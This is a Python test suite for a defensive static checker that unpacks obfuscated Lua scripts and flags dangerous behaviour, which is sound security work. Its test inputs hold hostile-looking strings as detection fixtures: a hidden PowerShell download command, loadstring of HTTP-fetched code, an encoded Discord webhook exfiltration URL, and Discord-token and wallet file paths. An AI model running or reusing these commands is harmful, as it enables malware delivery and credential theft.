import contextlib
import io
import os
import random
import tempfile
import time
import unittest
import zipfile
from unittest import mock

from lua_static_check import cli, files, luatext, pe, report, scan, unpack
from tests import samples

TEXTS = ["string", "print", "table.insert", "https://example.com/a", "os.execute", "x"]


class LuaText(unittest.TestCase):
    def test_unescape(self):
        self.assertEqual(luatext.unescape(rb"\104\x69\z   !\n\\"), b"hi!\n\\")

    def test_literals(self):
        values = [v for _, _, v in luatext.literals(rb"""a="x\"y" b='z' c=[==[q]]q]==]""")]
        self.assertEqual(values, [b'x"y', b"z", b"q]]q"])

    def test_plain_numbers(self):
        self.assertEqual(luatext.plain_numbers("0x10+0x1p4+0xZ"), "16+16+0xZ")

    def test_safe_removes_terminal_codes(self):
        self.assertNotIn("\x1b", luatext.safe("\x1b[2Jhello"))


class Unpackers(unittest.TestCase):
    def one(self, source, protector):
        results = unpack.unpack(source)
        self.assertEqual([r.protector for r in results], [protector])
        return results[0]

    def test_base85(self):
        data = bytes(range(256)) + bytes(8)
        self.assertEqual(unpack.base85(samples.base85(data).encode()), data)

    def test_lzw36(self):
        data = b"abababababab" * 20 + bytes(range(256))
        self.assertEqual(unpack.lzw36(samples.lzw36(data).encode()), data)

    def test_luraph13(self):
        for junk in (2, 4, 11):
            result = self.one(samples.luraph13(junk=junk), "Luraph 13")
            own, *script = result.functions
            self.assertLessEqual({t for t in samples.OWN if len(t) > 7}, set(own))
            # one group per function, eight texts in each
            self.assertEqual(script, [samples.SCRIPT[i:i + 8] for i in range(0, len(samples.SCRIPT), 8)])
            self.assertEqual(result.names[:2], ["the protector itself", "script, function 1"])
            self.assertTrue(result.mostly)
            self.assertFalse(result.complete)
            self.assertIn("<PACKED DATA>", result.loader)

    def test_luraph13_with_only_its_own_text(self):
        result = self.one(samples.luraph13(script=()), "Luraph 13")
        self.assertIn("table index is out of range", result.texts)
        self.assertFalse(result.mostly)
        self.assertIn("NOT checked", result.notes[0])

    def test_luraph14(self):
        texts = samples.SCRIPT + [f"menu entry number {i}" for i in range(20)] + ["a long text " * 30]
        result = self.one(samples.luraph14(texts), "Luraph 14")
        self.assertEqual(result.texts[:len(texts)], texts)
        self.assertTrue(result.mostly)
        self.assertFalse(result.complete)

    def test_unknown_luraph_version_is_not_passed_over(self):
        source = b'--[[ Luraph Obfuscator v99.1 ]] return f("LPH?' + b"zyxw~!" * 60 + b'")'
        result = self.one(source, "Luraph")
        self.assertIn("99.1", result.label)
        self.assertTrue(scan.scan(source).blind)
        self.assertEqual(report.describe("a.lua", source)[0], report.UNREADABLE)

    def test_unknown_luraph14(self):
        result = self.one(samples.luraph14(), "Luraph 14")
        self.assertEqual((result.texts, result.mostly, result.complete), ([], False, False))

    def test_ironbrew2(self):
        texts = [t * 6 for t in TEXTS]
        for key in (0, 77):
            result = self.one(samples.ironbrew2(texts, key), "IronBrew2")
            self.assertEqual(result.texts, texts)
            self.assertEqual(result.functions, [texts])
            self.assertTrue(result.complete)

    def test_ironbrew2_with_another_layout(self):
        texts = [t * 6 for t in TEXTS]
        result = self.one(samples.ironbrew2(texts, whole=False), "IronBrew2")
        self.assertEqual(result.texts, texts)
        self.assertFalse(result.complete)

    def test_moonsec(self):
        texts = TEXTS + ["local function", "return value", "get_players", "the quick brown fox jumps over it",
                         "another readable text that fills the data", "string.format and table.concat",
                         "print the result of the function and return"]
        result = self.one(samples.moonsec(texts), "MoonSec V3")
        self.assertEqual(result.texts, texts)
        self.assertTrue(result.complete)

    def test_moonsec_that_starts_with_a_long_picture(self):
        # mostly digits: few zero bytes and few letters to recognise the two keys by
        path = " ".join("%d.%03d,%d.%03d" % (i % 64, i * 37 % 1000, i * 7 % 64, i * 91 % 1000) for i in range(900))
        texts = ['<svg viewBox="0 0 64 64"><path d="M%s"/></svg>' % path, "Hotkeys", "Slow motion", "MISC"]
        for key in (18, 77, 201):
            self.assertEqual(self.one(samples.moonsec(texts, key=key), "MoonSec V3").texts, texts)

    def test_psu(self):
        texts = TEXTS + ["some longer text to make the container big enough for the check"]
        result = self.one(samples.psu(texts), "PSU")
        self.assertEqual(result.texts, texts)
        self.assertTrue(result.complete)

    def test_hidden_file(self):
        random.seed(1)
        data = b"MZ" + bytes(random.randrange(256) for _ in range(600))
        result = self.one(samples.hidden_file(data), "Hidden file")
        self.assertEqual(result.data, data)
        self.assertIn("WINDOWS PROGRAM", result.label)

    def test_plain_script_has_nothing_to_unpack(self):
        self.assertEqual(unpack.unpack(b"local a = 'LPH' print(a)" * 50), [])

    def test_damaged_data_does_not_crash(self):
        random.seed(2)
        good = [samples.luraph13(), samples.luraph14(samples.SCRIPT * 3), samples.ironbrew2(TEXTS * 9),
                samples.moonsec(TEXTS * 9), samples.psu(TEXTS * 9), samples.hidden_file(os.urandom(900))]
        for source in good:
            for _ in range(6):
                broken = bytearray(source)
                for _ in range(5):
                    broken[random.randrange(len(broken))] = random.randrange(256)
                unpack.unpack(bytes(broken[:random.randrange(len(broken))]))


class Scan(unittest.TestCase):
    def rules(self, source):
        return {rule for _, rule in scan.scan(source).hits}

    def test_clean_script(self):
        report = scan.scan(b"local x = 1\nprint(x + 1)")
        self.assertIsNone(report.level)
        self.assertEqual(report.blind, [])

    def test_plain_hit(self):
        self.assertEqual(scan.scan(b"os.execute('calc')").level, scan.HIGH)

    def test_a_variable_called_storage_is_harmless(self):
        self.assertEqual(self.rules(b"local storage = {}"), set())
        self.assertEqual(self.rules(b"local exodus = {} print(exodus.yaw)"), set())
        for path in (b"Discord/Local Storage/x", b"AppData/Exodus/x", b"exodus.wallet"):
            self.assertIn("looks for logins or wallets", self.rules(b"f('" + path + b"')"))

    def test_escaped_text(self):
        hidden = "".join("\\%d" % ord(c) for c in "powershell")
        self.assertIn("starts programs", self.rules(f'f("{hidden}")'.encode()))

    def test_escaped_text_split_over_lines(self):
        for source in (b'f("power\\z\n   shell")', b'f("\\112ower\\\nshell")', b"local a = 1\nf('\\x70owershell')"):
            expected = b"\\\n" not in source  # a real line break stays in the text
            self.assertEqual("starts programs" in self.rules(source), expected, source)

    def test_base64_text(self):
        import base64
        hidden = base64.b64encode(b"https://discord.com/api/webhooks/1/abc").decode()
        self.assertIn("can send data to a chat or upload site", self.rules(f'f("{hidden}")'.encode()))

    def test_other_ways_to_hide_text(self):
        import base64
        hidden = (b'f("power".."sh".."ell")', b"f(string.char(112,111,119,101,114,115,104,101,108,108))",
                  b'f("' + b"powershell -x".hex().encode() + b'")',
                  b'f("' + base64.b64encode("powershell -x".encode("utf-16-le")) + b'")')
        for source in hidden:
            self.assertIn("starts programs", self.rules(source), source)

    def test_utf16_script(self):
        for codec in ("utf-16", "utf-16-le"):
            data = "powershell -w hidden iwr http://a.example/x".encode(codec)
            self.assertEqual(files.kind(data), "text")
            self.assertLessEqual({"starts programs", "hides a command", "downloads files"},
                                 {rule for _, rule in scan.scan(data, "a.ps1").hits})

    def test_switched_off_code(self):
        for source in (b'--[[ os.execute("x") ]] print(1)', b'-- os.execute("x")\nprint(1)', b"--[==[ ]] os.execute('x') ]==]"):
            found = scan.scan(source)
            self.assertIsNone(found.level, source)
            self.assertIn((scan.HIGH, "starts programs"), found.off)

    def test_working_code_cannot_pose_as_a_comment(self):
        for source in (b"x = '--[[' os.execute('x') --]]", b'--\ros.execute("x")', b"don't -- os.execute('x')",
                       b'// --[[\nos.execute("x") --]]', b'x="a\\z\n --[[" os.execute("x") y="]]"', b"# --[[\nos.execute('x') --]]",
                       b'x="\\\r\n--[[" os.execute("x") --]]', b"`--[[` os.execute('x') --]]"):
            self.assertEqual(scan.scan(source).level, scan.HIGH, source)
        self.assertEqual(scan.scan(b"-- iex $x", "a.ps1").level, scan.HIGH)

    def test_declared_but_not_used(self):
        named = b"ffi.cdef[[ int URLDownloadToFileA(int); ]] "
        found = scan.scan(named)
        self.assertNotEqual(found.level, scan.HIGH)
        self.assertTrue(found.declared)
        for used in (b"lib.URLDownloadToFileA(1)", b'ffi.load("x")[n](1)', b"ffi.C[n](1)", b'lib["\\85RLDownloadToFileA"](1)'):
            self.assertEqual(scan.scan(named + used).level, scan.HIGH, used)

    def test_downloaded_code(self):
        for source in (b"loadstring(r.body)()", b"load(response)()", b'loadstring(game:HttpGet("x"))()', b"loadstring(http.get(x))()"):
            self.assertIn("runs downloaded text as code", self.rules(source))
        for source in (b"images.load(r.body)", b"cfg:load(response)", b"load(settings)"):
            self.assertNotIn("runs downloaded text as code", self.rules(source))

    def test_paste_site_is_a_note(self):
        self.assertEqual(scan.scan(b'http.get("https://pastebin.com/raw/abc")').level, scan.NOTE)
        self.assertEqual(scan.scan(b'http.post("https://pastebin.com/api/api_post.php")').level, scan.HIGH)

    def test_webhook_key_is_not_repeated(self):
        found = scan.scan(b'f("https://discord.com/api/webhooks/12/se-CR_et")')
        self.assertEqual(found.urls, ["https://discord.com/api/webhooks/12/(key hidden)"])

    def test_unknown_protector(self):
        data = random.Random(1).randbytes(9000)
        import base64
        code = b"local function f(a) return a end local x = '%s' return f(x)"
        self.assertTrue(scan.scan(code % base64.b64encode(data)).blind)
        self.assertTrue(scan.scan(code % data.hex().encode()).blind)
        self.assertFalse(scan.scan(code % base64.b64encode(b"\x89PNG\r\n\x1a\n" + data)).blind)
        self.assertFalse(scan.scan(base64.b64encode(data)).blind)  # only settings

    def test_text_inside_a_protector(self):
        self.assertIn("starts programs", self.rules(samples.ironbrew2(TEXTS * 5)))

    def test_partly_read_files_are_reported(self):
        self.assertTrue(scan.scan(samples.luraph13()).blind)
        self.assertFalse(scan.scan(samples.luraph14()).mostly)

    def test_patterns_stay_fast_on_packed_data(self):
        text = "".join(random.Random(3).choices("0123456789ABCDEF", k=300_000))
        started = time.perf_counter()
        for _, _, pattern in scan.RULES:
            pattern.findall(text)
        scan.URL.findall(text)
        self.assertLess(time.perf_counter() - started, 5)


class Report(unittest.TestCase):
    def test_names_the_function(self):
        texts = ["local function", "return value", "readfile", "URLDownloadToFileA", "string.format and table.concat",
                 "print the result of the function", "another readable text that fills the data"]
        result, headings, lines, _ = report.describe("a.lua", samples.moonsec(texts))
        self.assertEqual(result, "READ IT FIRST")
        self.assertEqual(headings, ["Goes online", "Files"])
        self.assertIn("| 0 | Goes online, Files | `URLDownloadToFileA`, `readfile` |", lines)

    def test_says_when_the_lists_are_incomplete(self):
        result, _, lines, _ = report.describe("a.lua", samples.luraph14())
        self.assertEqual(result, "Not fully readable")
        self.assertIn("incomplete", "\n".join(lines))

    def test_file_names_and_downloads(self):
        self.assertEqual(report.file_names('run("C:\\\\a b\\\\x.exe", "csgo/sound/s.wav") y.z'), ["b\\\\x.exe", "csgo/sound/s.wav"])
        _, _, lines, _ = report.describe("a.lua", b"get('https://a.example/pack.zip', 'https://b.example/forum')")
        self.assertIn("**Points straight at a file, so probably a download:** `https://a.example/pack.zip`", lines)

    def test_mostly_read_luraph_file(self):
        result, _, lines, _ = report.describe("a.lua", samples.luraph13())
        self.assertEqual(result, "Nothing bad found, small parts unread")
        self.assertIn("| script, function 1 | Files, Clipboard | `clipboard`, `readfile` |", lines)
        self.assertIn("| script, function 2 | Runs text as code | `loadstring` |", lines)
        self.assertNotIn("incomplete", "\n".join(lines))

    def test_harmless_script(self):
        result, headings, lines, _ = report.describe("a.lua", b"local speed = 5\nprint(speed)")
        self.assertEqual((result, headings), ("Nothing bad found", []))
        self.assertNotIn("speed", "\n".join(lines))

    def test_script_cannot_add_markdown(self):
        source = b'x = "https://a.example/`![x](https://b.example/p.png)|" readfile("a`|b.exe")'
        _, _, lines, _ = report.describe("a`|\n# b.lua", source)
        text = "\n".join(lines)
        self.assertNotIn("![x]", text.replace("`https://a.example/'![x]`", ""))
        self.assertNotIn("\n# b", text)
        self.assertNotIn("`|", text)


class Files(unittest.TestCase):
    def test_zip_inside_zip(self):
        inner, outer = io.BytesIO(), io.BytesIO()
        with zipfile.ZipFile(inner, "w") as z:
            z.writestr("a.lua", "print(1)")
        with zipfile.ZipFile(outer, "w") as z:
            z.writestr("b.zip", inner.getvalue())
        with tempfile.TemporaryDirectory() as folder:
            with open(os.path.join(folder, "c.zip"), "wb") as handle:
                handle.write(outer.getvalue())
            names = [e.name for e in files.walk(folder)]
        self.assertEqual(names, ["c.zip", "c.zip >> b.zip", "c.zip >> b.zip >> a.lua"])

    def folder(self, **contents):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        for name, data in contents.items():
            with open(os.path.join(folder.name, name), "wb") as handle:
                handle.write(data)
        return folder.name

    @staticmethod
    def locked_zip(data):
        """A zip that says its file is locked. The flag is set by hand, Python cannot make such files."""
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w") as z:
            z.writestr("a.lua", data)
        raw = bytearray(out.getvalue())
        raw[6] |= 1
        raw[raw.index(b"PK\1\2") + 8] |= 1
        return bytes(raw)

    def test_locked_zip(self):
        entry = [e for e in files.walk(self.folder(z=self.locked_zip("print(1)"))) if e.problem][0]
        self.assertIsNone(entry.same_as)
        self.assertIn("NOT CHECKED", entry.problem)
        entry = [e for e in files.walk(self.folder(z=self.locked_zip("print(1)"), zz=b"print(1)")) if e.problem][0]
        self.assertEqual(entry.same_as, "zz")

    @unittest.skipUnless(files._tar_program(), "no program for other archives here")
    def test_other_archives(self):
        import subprocess
        folder = self.folder(**{"a.lua": b"print(1)", "b.lua": b"print(2)"})
        for name, form in (("x.7z", "7zip"), ("x.tar", "ustar"), ("x.tgz", "ustar")):
            target = os.path.join(self.folder(), name)
            subprocess.run([files._tar_program(), *(["-z"] if name == "x.tgz" else []), "--format", form, "-cf", target,
                            "-C", folder, "a.lua", "b.lua"], check=True)
            found = list(files.walk(target))
            self.assertEqual([e.name for e in found], [name, name + " >> a.lua", name + " >> b.lua"])
            self.assertEqual([e.data for e in found[1:]], [b"print(1)", b"print(2)"])
            with open(target, "rb") as handle:
                cut = handle.read()[:-700 if name == "x.tar" else -30]
            broken = list(files.walk(self.folder(x=cut[:1100] if name == "x.tar" else cut)))
            self.assertTrue(any(e.problem for e in broken), name)

    def test_other_archive_without_a_program_for_it(self):
        with mock.patch.object(files, "_tar_program", lambda: None):
            self.assertIn("NOT CHECKED", list(files.walk(self.folder(x=b"Rar!\x1a\7\0")))[-1].problem)

    def test_damaged_zip_is_reported(self):
        with tempfile.TemporaryDirectory() as folder:
            with open(os.path.join(folder, "c.zip"), "wb") as handle:
                handle.write(b"PK\3\4 not really")
            self.assertTrue(any(e.problem for e in files.walk(folder)))


class Pe(unittest.TestCase):
    def test_imports_and_abilities(self):
        image = pe.PE(samples.dll({"KERNEL32.dll": ["CreateProcessW", "Sleep"], "WININET.dll": ["InternetOpenA"]}))
        self.assertTrue(image.is_dll)
        self.assertEqual(image.imports["KERNEL32.dll"], ["CreateProcessW", "Sleep"])
        self.assertEqual({label for label, _ in image.abilities()}, {"starts programs", "goes online"})

    def test_damaged(self):
        good = samples.dll({"KERNEL32.dll": ["Sleep"]})
        for data in (b"", b"MZ", b"MZ" + bytes(100), good[:200]):
            with self.assertRaises(pe.NotPE):
                pe.PE(data)


class CommandLine(unittest.TestCase):
    def run_cli(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = cli.main(list(args))
        return code, out.getvalue(), err.getvalue()

    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.folder = folder.name
        self.write("bad.lua", b"-- line one\nos.execute('x')\n")
        self.write("good.lua", b"print(1)\n")
        self.write("packed.lua", samples.ironbrew2(TEXTS * 5))
        self.write("fake.lua", samples.dll({"KERNEL32.dll": ["WinExec"]}))

    def write(self, name, data):
        with open(os.path.join(self.folder, name), "wb") as handle:
            handle.write(data)

    def test_list(self):
        code, out, _ = self.run_cli("list", self.folder)
        self.assertEqual(code, 0)
        self.assertRegex(out, r"WINDOWS PROGRAM\s+fake\.lua\s+<-- look at this")

    def test_scan(self):
        code, out, _ = self.run_cli("scan", self.folder)
        self.assertEqual(code, 1)
        self.assertIn("[HIGH] bad.lua", out)
        self.assertIn("[HIGH] fake.lua", out)
        self.assertNotIn("good.lua", out)

    def test_show(self):
        _, out, _ = self.run_cli("show", self.folder, r"os\.execute")
        self.assertIn("bad.lua:2", out)

    def test_report_never_overwrites(self):
        target = os.path.join(self.folder, "report.md")
        self.assertEqual(self.run_cli("report", self.folder, "-o", target)[0], 0)
        with open(target, encoding="utf-8") as handle:
            text = handle.read()
        self.assertIn("| `bad.lua` | READ IT FIRST |", text)
        self.assertIn("| `fake.lua` | PROGRAM, not a script |", text)
        self.assertIn("- **Starts programs:** `WinExec`", text)
        self.assertEqual(self.run_cli("report", self.folder, "-o", target)[0], 2)

    def test_check(self):
        self.write("note.lua", b'http.get("https://pastebin.com/raw/abc")')
        for args in (("check", self.folder), (self.folder,), (self.folder, "--jobs", "2")):
            code, out, _ = self.run_cli(*args)
            self.assertEqual(code, 1)
            self.assertIn("READ IT FIRST: bad.lua", out)
            self.assertIn("read the note: note.lua", out)
            self.assertIn("PROGRAM, not a script: fake.lua", out)
            self.assertNotIn("good.lua", out)
        self.assertIn("good.lua", self.run_cli("check", self.folder, "--all")[1])
        self.assertEqual(self.run_cli("check", os.path.join(self.folder, "good.lua"))[0], 0)

    def test_check_in_several_processes(self):
        for i in range(3):
            self.write(f"big{i}.lua", b"print(%d)\n" % i * 200_000)
        one, many = report.check(self.folder, 1), report.check(self.folder, 2)
        self.assertEqual(one[0], many[0])

    def test_decode(self):
        self.write("l.lua", samples.luraph13())
        target = os.path.join(self.folder, "out")
        code, out, _ = self.run_cli("decode", self.folder, "-o", target)
        self.assertEqual(code, 0)
        self.assertIn("2 protected scripts decoded", out)
        self.assertEqual(sorted(os.listdir(target)), ["001_l.lua.txt", "002_packed.lua.txt"])
        with open(os.path.join(target, "001_l.lua.txt"), encoding="utf-8") as handle:
            text = handle.read()
        self.assertIn("--- script, function 1 ---\nset_event_callback\nget_local_player\n", text)
        self.assertEqual(self.run_cli("decode", self.folder, "-o", target)[0], 2)

    def test_unpack_never_overwrites(self):
        target = os.path.join(self.folder, "out")
        packed = os.path.join(self.folder, "packed.lua")
        self.assertEqual(self.run_cli("unpack", packed, "-o", target)[0], 0)
        self.assertEqual(sorted(os.listdir(target)), ["00.bin", "00.texts.txt"])
        self.assertEqual(self.run_cli("unpack", packed, "-o", target)[0], 2)

    def test_pe(self):
        code, out, _ = self.run_cli("pe", os.path.join(self.folder, "fake.lua"))
        self.assertEqual(code, 0)
        self.assertIn("starts programs: WinExec", out)

    def test_missing_folder(self):
        missing, target = os.path.join(self.folder, "nope"), os.path.join(self.folder, "r.md")
        for args in (("list", missing), ("scan", missing), ("show", missing, "x"), ("report", missing, "-o", target)):
            code, _, err = self.run_cli(*args)
            self.assertEqual(code, 2, args)
            self.assertIn("not found", err)
        self.assertFalse(os.path.exists(target))

    def test_folder_that_cannot_be_opened(self):
        def closed(path, onerror):
            onerror(PermissionError(13, "Permission denied", os.path.join(path, "locked")))
            return []

        with mock.patch("os.walk", closed):
            _, out, _ = self.run_cli("scan", self.folder)
        self.assertIn("[NOT CHECKED] locked: cannot open folder", out)

    def test_missing_file(self):
        self.assertEqual(self.run_cli("pe", os.path.join(self.folder, "nope"))[0], 2)


if __name__ == "__main__":
    unittest.main()
